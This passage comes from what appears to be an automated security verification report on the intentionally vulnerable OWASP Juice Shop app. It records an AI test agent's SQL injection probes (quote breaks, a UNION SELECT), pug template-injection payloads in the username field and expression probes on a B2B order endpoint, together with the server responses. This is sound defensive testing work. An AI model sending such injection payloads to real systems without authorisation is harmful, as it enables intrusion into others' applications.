Test agent: Repeat balanced single quote: again returns 401, confirming stable split.
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"vrf4495315a","email":"vrf4495315a@example.com''"}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 10** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Repeat double-quote break: 401.
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"vrf4495315a","email":"vrf4495315a@example.com\""}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 11** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Repeat double-quote balance: 401.
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"vrf4495315a","email":"vrf4495315a@example.com\"\""}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 12** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Repeat backtick break: 401.
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"vrf4495315a","email":"vrf4495315a@example.com`"}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 13** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Repeat backtick balance: 401.
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"vrf4495315a","email":"vrf4495315a@example.com``"}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/user/login` as code.
- **Test** — Recorded 12 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /rest/user/login
Responses  crafted 500 · 401

the agent said: "The Verifier's control-character probe on this input, run before the declared experiment (VER-054)"
```

</details>

Cross-run key `routes/login.ts|CWE-89` · files: `evidence/T-004-653dd8d58f7f2c58-exchanges.json`, `evidence/T-004-653dd8d58f7f2c58-poc.har`, `evidence/T-004-653dd8d58f7f2c58-sql-injection-in-login-authentication-query-http-1.png`, `evidence/T-004-653dd8d58f7f2c58-sql-injection-in-login-authentication-query-http-2.png`

##### ▫ Variant variant-002

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | 🔴 Critical, unchanged | CWE-89 · injection | [F-004](../assessment/appsec-assessment-juice-shop-standard.html#t-004) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

Cross-run key `routes/login.ts|CWE-89`

<a id="t-005"></a>
#### 🟥 T-005 · SQL injection in product search query — routes/search.ts:23

**Verified** · confidence medium · 🔴 Critical, unchanged

**What the test showed:** A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.

**Limits:** 1 of 3 variants tested. Result based on variant variant-001. Only the cited requests are covered. Further effects such as a login bypass require separate proof.

[test details](#details-t-005)

##### 🟥 Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-89 · injection | not-reviewed | 2027-01-01 21:06 CET | [F-005](../assessment/appsec-assessment-juice-shop-standard.html#t-005) |

**What the test showed:** SQL injection through q, because only a syntax break in q makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced "'", steps 4, 10: no engine error; balanced '"', steps 6, 12: no engine error; balanced '`', steps 8, 14: no engine error; syntax break "'", steps 3, 9: engine error; syntax break '"', steps 5, 11: no engine error; syntax break '`', steps 7, 13: no engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** cited requests only
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **3** | `GET /rest/products/search?q=apple%27` | anonymous | 500, 994 bytes |
| **4** | `GET /rest/products/search?q=apple%27%27` | anonymous | 200, 30 bytes |
| **5** | `GET /rest/products/search?q=apple%22` | anonymous | 200, 30 bytes |
| **6** | `GET /rest/products/search?q=apple%22%22` | anonymous | 200, 30 bytes |
| **7** | `GET /rest/products/search?q=apple%60` | anonymous | 200, 30 bytes |
| **8** | `GET /rest/products/search?q=apple%60%60` | anonymous | 200, 30 bytes |
| **9** | `GET /rest/products/search?q=apple%27` | anonymous | 500, 994 bytes |
| **10** | `GET /rest/products/search?q=apple%27%27` | anonymous | 200, 30 bytes |
| **11** | `GET /rest/products/search?q=apple%22` | anonymous | 200, 30 bytes |
| **12** | `GET /rest/products/search?q=apple%22%22` | anonymous | 200, 30 bytes |
| **13** | `GET /rest/products/search?q=apple%60` | anonymous | 200, 30 bytes |
| **14** | `GET /rest/products/search?q=apple%60%60` | anonymous | 200, 30 bytes |
| 17 | `GET /rest/products/search?q=apple` | anonymous | 200, 1617 bytes |
| 18 | `GET /rest/products/search?q=%27++UNION+SELECT+%273cfc132f5592%27%7C%7C%279c3ecb6634c8%27%…` | anonymous | 500, 982 bytes |

##### Evidence images

![Evidence image evidence/T-005-5f67ad265dbe5877-sql-injection-in-product-search-query-http-1.png](evidence/T-005-5f67ad265dbe5877-sql-injection-in-product-search-query-http-1.png)

![Evidence image evidence/T-005-5f67ad265dbe5877-sql-injection-in-product-search-query-http-2.png](evidence/T-005-5f67ad265dbe5877-sql-injection-in-product-search-query-http-2.png)

![Evidence image evidence/T-005-5f67ad265dbe5877-sql-injection-in-product-search-query-explanation-1.png](evidence/T-005-5f67ad265dbe5877-sql-injection-in-product-search-query-explanation-1.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-005-5f67ad265dbe5877-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 3, whose answer is withheld or not kept; the excerpt of step 4, whose answer is withheld or not kept; the excerpt of step 9, whose answer is withheld or not kept; mark 1, which is not in the URL-decoded request of step 3; mark 2, which is not in the URL-decoded request of step 4. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 5, 6, 7, 8, 10, 11, 12, 13, 14.

```text
Test agent's account: The attacker sends a single unescaped quote in the search query parameter to probe for SQL injection. The backend returns a 500 engine error only when the quote is unbalanced (syntax break), and a normal 200 when the same character is balanced (two quotes), showing the input reaches the SQL parser unsanitized and confirming injection.
```

**Attack · step 3** · `GET /rest/products/search?q=apple%27` as anonymous → 500, 994 bytes

```text
Test agent: Attacker sends an unbalanced single quote in q
Verifier's observation: engine error
⟦HTTP/1.1 500 Internal Server Error⟧: Engine error from unsanitized SQL concatenation
```

```http
GET /rest/products/search?q=apple' HTTP/1.1

⟦HTTP/1.1 500 Internal Server Error⟧

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 4** · `GET /rest/products/search?q=apple%27%27` as anonymous → 200, 30 bytes

```text
Test agent: Same character sent balanced (two quotes) as a control
Verifier's observation: no engine error
```

```http
GET /rest/products/search?q=apple'' HTTP/1.1

HTTP/1.1 200 OK

[answer withheld from models; kept for the operator in the HAR file]
```

**Outcome · step 9** · `GET /rest/products/search?q=apple%27` as anonymous → 500, 994 bytes

```text
Test agent: Repeat of the unbalanced-quote probe reproduces the engine error
Verifier's observation: engine error
```

```http
GET /rest/products/search?q=apple' HTTP/1.1

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 6** (balanced '"') · `GET /rest/products/search?q=apple%22%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple""
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 8** (balanced '`') · `GET /rest/products/search?q=apple%60%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple``
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 10** (balanced "'") · `GET /rest/products/search?q=apple%27%27` as anonymous → 200, 30 bytes

```text
input, decoded: apple''
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%27%27⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 12** (balanced '"') · `GET /rest/products/search?q=apple%22%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple""
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 14** (balanced '`') · `GET /rest/products/search?q=apple%60%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple``
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 5** (syntax break '"') · `GET /rest/products/search?q=apple%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple"
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 7** (syntax break '`') · `GET /rest/products/search?q=apple%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple`
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 11** (syntax break '"') · `GET /rest/products/search?q=apple%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple"
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 13** (syntax break '`') · `GET /rest/products/search?q=apple%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple`
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/search` as code.
- **Test** — Recorded 14 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/search
Responses  baseline 200, 1617 B; crafted 500 · 200 · 500, 982 B

the agent said: "The Verifier's control-character probe on this input, run before the declared experiment (VER-054)"

experiment check: the controls stopped at step 18, where control 'true #1' got an engine error that is not a column-count error, so another column count cannot help and the remaining ones were not tried
```

</details>

Cross-run key `routes/search.ts|CWE-89` · files: `evidence/T-005-5f67ad265dbe5877-exchanges.json`, `evidence/T-005-5f67ad265dbe5877-poc.har`, `evidence/T-005-5f67ad265dbe5877-sql-injection-in-product-search-query-http-1.png`, `evidence/T-005-5f67ad265dbe5877-sql-injection-in-product-search-query-http-2.png`, `evidence/T-005-5f67ad265dbe5877-sql-injection-in-product-search-query-explanation-1.png`

##### ▫ Variant variant-002

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | 🔴 Critical, unchanged | CWE-89 · injection | [F-005](../assessment/appsec-assessment-juice-shop-standard.html#t-005) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

Cross-run key `routes/search.ts|CWE-89`

##### ▫ Variant variant-003

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | 🔴 Critical, unchanged | CWE-89 · injection | [F-005](../assessment/appsec-assessment-juice-shop-standard.html#t-005) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

Cross-run key `routes/search.ts|CWE-89`

### Code injection

<a id="t-011"></a>
#### 🟦 T-011 · Code execution — routes/userProfile.ts:65

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🔴 Critical, unchanged | CWE-95 · injection | clear | 2027-01-01 21:08 CET | [F-011](../assessment/appsec-assessment-juice-shop-standard.html#t-011) |

Runtime test: no result. Agent's assessment: Variant variant-001 is scoped to GET /profile only.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **7** | `GET /profile` | account-1 | 200, 5090 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-011-79c93bc9bff093b5-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Step 7** · `GET /profile` as account-1 → 200, 5090 bytes

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

Visible text: OWASP Juice Shop arrow_back Back OWASP Juice Shop User Profile \ File Upload: Upload Picture or Image URL: Link Image Email: Role: diamond Become a deluxe member Username: Set Username
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input as code.
- **Test** — Recorded 1 HTTP response.
- **Result** — No conclusive result was recorded.
- **Runtime test** — no result. Agent's assessment: Variant variant-001 is scoped to GET /profile only.

Cross-run key `routes/userprofile.ts|code-eval` · files: `evidence/T-011-79c93bc9bff093b5-poc.har`, `evidence/T-011-79c93bc9bff093b5-code-execution-http-1.png` · [test details](#details-t-011)

<a id="t-052"></a>
#### 🟦 T-052 · Request-controlled expression evaluated by notevil — routes/b2bOrder.ts:23

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟦 **Confirmed in code** (AppSec Analyzer, static analysis) | 🟠 High, unchanged | CWE-94 · injection | clear | 2027-01-01 21:17 CET | [F-052](../assessment/appsec-assessment-juice-shop-standard.html#t-052) |

Runtime test: no result. No proof: the test ran, but fresh arithmetic results were not returned in the controls' answers.

- **Limits:** The runtime test neither reproduced the weakness nor ruled it out.
- **Saved runtime verdict:** `inconclusive`, low confidence

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 4 | `POST /b2b/v2/orders` | account-1 | 500, 2703 bytes |
| 5 | `POST /b2b/v2/orders` | account-1 | 500, 2703 bytes |
| 6 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 7 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 8 | `POST /b2b/v2/orders` | account-1 | 500, 2987 bytes |
| 9 | `POST /b2b/v2/orders` | account-1 | 500, 2993 bytes |
| 10 | `POST /b2b/v2/orders` | account-1 | 500, 2980 bytes |
| 11 | `POST /b2b/v2/orders` | account-1 | 500, 2980 bytes |
| 12 | `POST /b2b/v2/orders` | account-1 | 500, 2703 bytes |
| 13 | `POST /b2b/v2/orders` | account-1 | 500, 2703 bytes |
| 14 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 15 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 16 | `POST /b2b/v2/orders` | account-1 | 500, 2987 bytes |
| 17 | `POST /b2b/v2/orders` | account-1 | 500, 2993 bytes |
| 18 | `POST /b2b/v2/orders` | account-1 | 500, 2980 bytes |
| … | 11 more in the HAR file | | |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-052-0915766c496613d7-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Normal request · step 22** (baseline input) · `POST /b2b/v2/orders` as account-1 → 200, 86 bytes

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"marker":"vrff0884fe6","orderLinesData":"⟦[{\⟧"productId\":1,\"quantity\":1}]"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

⟦{"orderNo":"e60920a7b739e34c66209fe5dce70607","paymentDue":"2027-01-15T20:16:01.740Z"}⟧
```

**Normal request · step 27** (baseline input) · `POST /b2b/v2/orders` as account-1 → 200, 86 bytes

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"marker":"vrff0884fe6","orderLinesData":"⟦[{\⟧"productId\":1,\"quantity\":1}]"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

⟦{"orderNo":"f4b02bc37065f05cfd661835c041faa5","paymentDue":"2027-01-15T20:16:02.739Z"}⟧
```

**Attack · step 23** (true condition) · `POST /b2b/v2/orders` as account-1 → 200, 86 bytes

```text
its computed result in the answer: no
Compared with the normal request in step 22: same status 200; 1 of 2 JSON values differ, e.g. /paymentDue: "2027-01-15T20:16:01.740Z" → "2027-01-15T20:16:01.939Z".
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"marker":"vrff0884fe6","orderLinesData":"⟦6511*6753⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"orderNo":"e60920a7b739e34c66209fe5dce70607","paymentDue":"2027-01-15T20:16:01.939Z"}
```

**Attack · step 24** (false condition) · `POST /b2b/v2/orders` as account-1 → 200, 86 bytes

```text
its computed result in the answer: no
Compared with the normal request in step 22: same status 200; 2 of 2 JSON values differ, e.g. /orderNo: "e60920a7b739e34c66209fe5dce70607" → "f4b02bc37065f05cfd661835c041faa5"; /paymentDue: "2027-01-15T20:16:01.740Z" → "2027-01-15T20:16:02.139Z".
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"marker":"vrff0884fe6","orderLinesData":"⟦6511+6753⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"orderNo":"f4b02bc37065f05cfd661835c041faa5","paymentDue":"2027-01-15T20:16:02.139Z"}
```

**Attack · step 25** (true condition, second form) · `POST /b2b/v2/orders` as account-1 → 200, 86 bytes

```text
its computed result in the answer: no
Compared with the normal request in step 22: same status 200; 2 of 2 JSON values differ, e.g. /orderNo: "e60920a7b739e34c66209fe5dce70607" → "f4b02bc37065f05cfd661835c041faa5"; /paymentDue: "2027-01-15T20:16:01.740Z" → "2027-01-15T20:16:02.339Z".
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"marker":"vrff0884fe6","orderLinesData":"⟦6511*6754⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"orderNo":"f4b02bc37065f05cfd661835c041faa5","paymentDue":"2027-01-15T20:16:02.339Z"}
```

**Attack · step 26** (false condition, second form) · `POST /b2b/v2/orders` as account-1 → 200, 86 bytes

```text
its computed result in the answer: no
Compared with the normal request in step 22: same status 200; 2 of 2 JSON values differ, e.g. /orderNo: "e60920a7b739e34c66209fe5dce70607" → "f4b02bc37065f05cfd661835c041faa5"; /paymentDue: "2027-01-15T20:16:01.740Z" → "2027-01-15T20:16:02.539Z".
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"marker":"vrff0884fe6","orderLinesData":"⟦6511+6754⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"orderNo":"f4b02bc37065f05cfd661835c041faa5","paymentDue":"2027-01-15T20:16:02.539Z"}
```

**Attack · step 28** (true condition) · `POST /b2b/v2/orders` as account-1 → 200, 86 bytes

```text
its computed result in the answer: no
Compared with the normal request in step 22: same status 200; 2 of 2 JSON values differ, e.g. /orderNo: "e60920a7b739e34c66209fe5dce70607" → "f4b02bc37065f05cfd661835c041faa5"; /paymentDue: "2027-01-15T20:16:01.740Z" → "2027-01-15T20:16:02.939Z".
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"marker":"vrff0884fe6","orderLinesData":"⟦6511*6753⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"orderNo":"f4b02bc37065f05cfd661835c041faa5","paymentDue":"2027-01-15T20:16:02.939Z"}
```

**Attack · step 29** (false condition) · `POST /b2b/v2/orders` as account-1 → 200, 86 bytes

```text
its computed result in the answer: no
Compared with the normal request in step 22: same status 200; 2 of 2 JSON values differ, e.g. /orderNo: "e60920a7b739e34c66209fe5dce70607" → "d47402832ac9fd82bca37e46e389caed"; /paymentDue: "2027-01-15T20:16:01.740Z" → "2027-01-15T20:16:03.139Z".
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"marker":"vrff0884fe6","orderLinesData":"⟦6511+6753⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"orderNo":"d47402832ac9fd82bca37e46e389caed","paymentDue":"2027-01-15T20:16:03.139Z"}
```

**Attack · step 30** (true condition, second form) · `POST /b2b/v2/orders` as account-1 → 200, 86 bytes

```text
its computed result in the answer: no
Compared with the normal request in step 22: same status 200; 2 of 2 JSON values differ, e.g. /orderNo: "e60920a7b739e34c66209fe5dce70607" → "d47402832ac9fd82bca37e46e389caed"; /paymentDue: "2027-01-15T20:16:01.740Z" → "2027-01-15T20:16:03.339Z".
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"marker":"vrff0884fe6","orderLinesData":"⟦6511*6754⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"orderNo":"d47402832ac9fd82bca37e46e389caed","paymentDue":"2027-01-15T20:16:03.339Z"}
```

**Attack · step 31** (false condition, second form) · `POST /b2b/v2/orders` as account-1 → 200, 86 bytes

```text
its computed result in the answer: no
Compared with the normal request in step 22: same status 200; 2 of 2 JSON values differ, e.g. /orderNo: "e60920a7b739e34c66209fe5dce70607" → "d47402832ac9fd82bca37e46e389caed"; /paymentDue: "2027-01-15T20:16:01.740Z" → "2027-01-15T20:16:03.539Z".
```

```http
POST /b2b/v2/orders HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"marker":"vrff0884fe6","orderLinesData":"⟦6511+6754⟧"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"orderNo":"d47402832ac9fd82bca37e46e389caed","paymentDue":"2027-01-15T20:16:03.539Z"}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/b2b/v2/orders` as code.
- **Test** — Recorded 26 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — fresh arithmetic results were not returned in the controls' answers.
- **Runtime test** — no result. No proof: the test ran, but fresh arithmetic results were not returned in the controls' answers.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /b2b/v2/orders
Responses  baseline 200, 86 B; crafted 500 · 200, 86 B

the agent said: "orderLinesData is evaluated by notevil as a JS expression; a harmless arithmetic expression should evaluate to a numeric result, proving code evaluation of request-controlled input."

experiment check: fresh arithmetic results were not returned in the controls' answers
verdict not accepted: the planned response observation cannot be compared (experiment of step 21)
```

</details>

Cross-run key `routes/b2border.ts|code-eval` · files: `evidence/T-052-0915766c496613d7-poc.har`, `evidence/T-052-0915766c496613d7-request-controlled-expression-evaluated-by-notevil-http-1…` · [test details](#details-t-052)

### Template injection

<a id="t-041"></a>
#### 🟥 T-041 · Input compiled as template source — routes/userProfile.ts:90

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-1336 · injection | not-reviewed | 2027-01-01 21:09 CET | [F-041](../assessment/appsec-assessment-juice-shop-standard.html#t-041) |

**What the test showed:** Template injection through username, because the answer holds the result of an expression sent in username.

- ✓ **Why this proves it:** Each answer holds the result of an expression the Verifier generated at random for it, so the backend evaluated the input.
- ✓ **All steps:** baseline input, steps 38, 48: 302; baseline input, read with /profile, steps 39, 49: 200; true condition, steps 40, 44, 50, 54: 302, the same answer; true condition, read with /profile, steps 41, 45, 51, 55: its result returned; false condition, steps 42, 46, 52, 56: 302, the same answer; false condition, read with /profile, steps 43, 47, 53, 57: its result returned. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 3 | `POST /profile` | account-1 | 302, 30 bytes |
| 4 | `GET /profile` | account-1 | 200, 5142 bytes |
| 5 | `POST /profile` | account-1 | 302, 30 bytes |
| 6 | `GET /profile` | account-1 | 200, 5140 bytes |
| 7 | `POST /profile` | account-1 | 302, 30 bytes |
| 8 | `GET /profile` | account-1 | 200, 5142 bytes |
| 9 | `POST /profile` | account-1 | 302, 30 bytes |
| 10 | `GET /profile` | account-1 | 200, 5140 bytes |
| 11 | `POST /profile` | account-1 | 302, 30 bytes |
| 12 | `GET /profile` | account-1 | 200, 5145 bytes |
| 13 | `POST /profile` | account-1 | 302, 30 bytes |
| 14 | `GET /profile` | account-1 | 200, 5143 bytes |
| 15 | `POST /profile` | account-1 | 302, 30 bytes |
| 16 | `GET /profile` | account-1 | 500, 1044 bytes |
| 17 | `POST /profile` | account-1 | 302, 30 bytes |
| … | 37 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-041-input-compiled-as-template-source-http-1.png](evidence/T-041-input-compiled-as-template-source-http-1.png)

![Evidence image evidence/T-041-input-compiled-as-template-source-http-2.png](evidence/T-041-input-compiled-as-template-source-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-041-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 48, 49, 50, 51, 52, 53, 54, 55, 56, 57.

```text
Test agent's account: Attacker-controlled username value wrapped in pug's #{...} syntax is evaluated server-side as a JavaScript expression instead of rendered as text: #{1542*4842} returns 7466364 and #{1542+4842} returns 6384 in the rendered profile page, proving arbitrary expression evaluation (CWE-1336).
```

**Normal request · step 38** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Set username to plain baseline value
```

```http
POST /profile HTTP/1.1

username=vrfc82667c4plainusername

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Normal request · step 39** · `GET /profile` as account-1 → 200, 5138 bytes

```text
Test agent: Baseline profile read shows literal username
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title>
```

**Attack · step 40** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Set username to marker+#{1542*4842} multiplication expression
```

```http
POST /profile HTTP/1.1

username=vrfc82667c4#{1542*4842}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 41** · `GET /profile` as account-1 → 200, 5131 bytes

```text
Test agent: Profile page shows computed product 7466364, not literal expression
Verifier's observation: its result returned
⟦vrfc82667c47466364⟧: Marker followed by computed product, proving expression evaluation
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

\⟦vrfc82667c47466364⟧</p>
```

**Control · step 42** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Set username to marker+#{1542+4842} addition expression
```

```http
POST /profile HTTP/1.1

username=vrfc82667c4#{1542+4842}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Control · step 43** · `GET /profile` as account-1 → 200, 5128 bytes

```text
Test agent: Profile page shows computed sum 6384, confirming server-side arithmetic evaluation
Verifier's observation: its result returned
⟦vrfc82667c46384⟧: Marker followed by computed sum, confirming evaluation not text injection
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

\⟦vrfc82667c46384⟧</p>
```

**Attack · step 44** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Second multiplication pair #{1542*4843}
```

```http
POST /profile HTTP/1.1

username=vrfc82667c4#{1542*4843}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 45** · `GET /profile` as account-1 → 200, 5131 bytes

```text
Test agent: Profile page shows computed product 7467906
Verifier's observation: its result returned
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

\vrfc82667c47467906</p>
```

**Control · step 46** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Second addition pair #{1542+4843}
```

```http
POST /profile HTTP/1.1

username=vrfc82667c4#{1542+4843}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Control · step 47** · `GET /profile` as account-1 → 200, 5128 bytes

```text
Test agent: Profile page shows computed sum 6385
Verifier's observation: its result returned
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

\vrfc82667c46385</p>
```

**Normal request · step 48** (baseline input) · `POST /profile` as account-1 → 302, 30 bytes

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=vrfc82667c4plainusername⟧

